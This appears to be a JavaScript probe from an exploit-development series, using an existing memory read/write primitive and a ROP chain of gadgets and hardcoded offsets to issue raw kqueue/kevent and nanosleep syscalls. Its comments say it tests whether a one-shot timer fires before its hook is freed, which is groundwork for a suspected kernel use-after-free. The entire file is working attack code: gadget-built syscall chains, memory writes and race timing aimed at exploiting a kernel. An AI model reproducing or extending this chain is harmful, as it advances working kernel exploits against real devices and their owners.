// probe107 — timing diagnostic: is the 1 ms hrt timer expired at the 1 ms mark?
//
// probe104/105/106 all returned clean. Two explanations:
//   (a) the 1 ms nanosleep returns before the callout fires, so EV_DELETE
//       cancels a still-pending timer (no task, no UAF);
//   (b) the callout fires, the taskqueue worker runs the task on the live
//       objects, and only then does EV_DELETE free the hook.
//
// This probe arms one 1 ms hrt timer, sleeps 1 ms, then does a non-blocking
// kevent GET (nevents=1, zero timeout). The return is the number of pending
// events: 1 = the timer had fired (callout ran, event active); 0 = not yet.
// The GET also detaches the one-shot knote, which is the same free path.
//
// Low risk: one timer, no reclaim, no decoys.
const P107_IDENT = 0x4400;

function poc_run() {
  const b = Number(native_context.targets.errno_fn) - OFFSETS.lk_errno;
  const t = native_context.targets;
  const backing = native_context.stage.backing;
  const KQUEUE = b + 0x1d2d0;
  const KEVENT = b + 0x1b4b0;
  const MOV_EDI = native_context.module + 0x25b5a51;

  const ts = malloc(16);
  write64(ts, 0);
  write64(ts + 8, 1000000); // 1 ms

  const tsZero = malloc(16);
  write64(tsZero, 0);
  write64(tsZero + 8, 0);

  const tsTail = malloc(16);
  write64(tsTail, 0);
  write64(tsTail + 8, 5000000);

  const ch = malloc(0x20);
  write64(ch, P107_IDENT);
  write16(ch + 8, -15);
  write16(ch + 10, 0x11); // EV_ADD | EV_ONESHOT
  write32(ch + 12, 0);
  write64(ch + 16, ts);
  write64(ch + 24, 0);

  const evbuf = malloc(0x20);
  for (let i = 0; i < 0x20; i++) write8(evbuf + i, 0);

  const calls = [];
  const nextSlot = () => backing + RESULT_OFF + (calls.length + 1) * 8;

  const kqSlot = (() => {
    const slot = nextSlot();
    calls.push({ address: KQUEUE, args: [], tag: 'kq' });
    return slot;
  })();

  const rawKevent = (change, nchanges, eventlist, nevents, timeout, tag) => {
    const self = nextSlot();
    calls.push({
      raw: [
        t.pop_rax, 363,
        t.pop_rdi, kqSlot,
        MOV_EDI,
        t.pop_rsi, change,
        t.pop_rdx, nchanges,
        t.pop_rcx, eventlist,
        t.pop_r8, nevents,
        t.pop_r9, timeout,
        KEVENT,
        t.pop_rdi, self,
        t.store_rax,
      ],
      tag,
    });
  };

  rawKevent(ch, 1, 0, 0, 0, 'arm');
  calls.push({ rax: 240, address: t.syscall_wrapper, args: [ts, 0, 0, 0, 0, 0], tag: 'sleep1ms' });
  rawKevent(0, 0, evbuf, 1, tsZero, 'get');
  calls.push({ rax: 240, address: t.syscall_wrapper, args: [tsTail, 0, 0, 0, 0, 0], tag: 'tail' });
  calls.push({ address: t.errno_fn, args: [], tag: 'errno' });

  globalThis.PROBE_OUTPUTS = [{ tag: 'ev', addr: evbuf, length: 0x20 }];
  return calls;
}
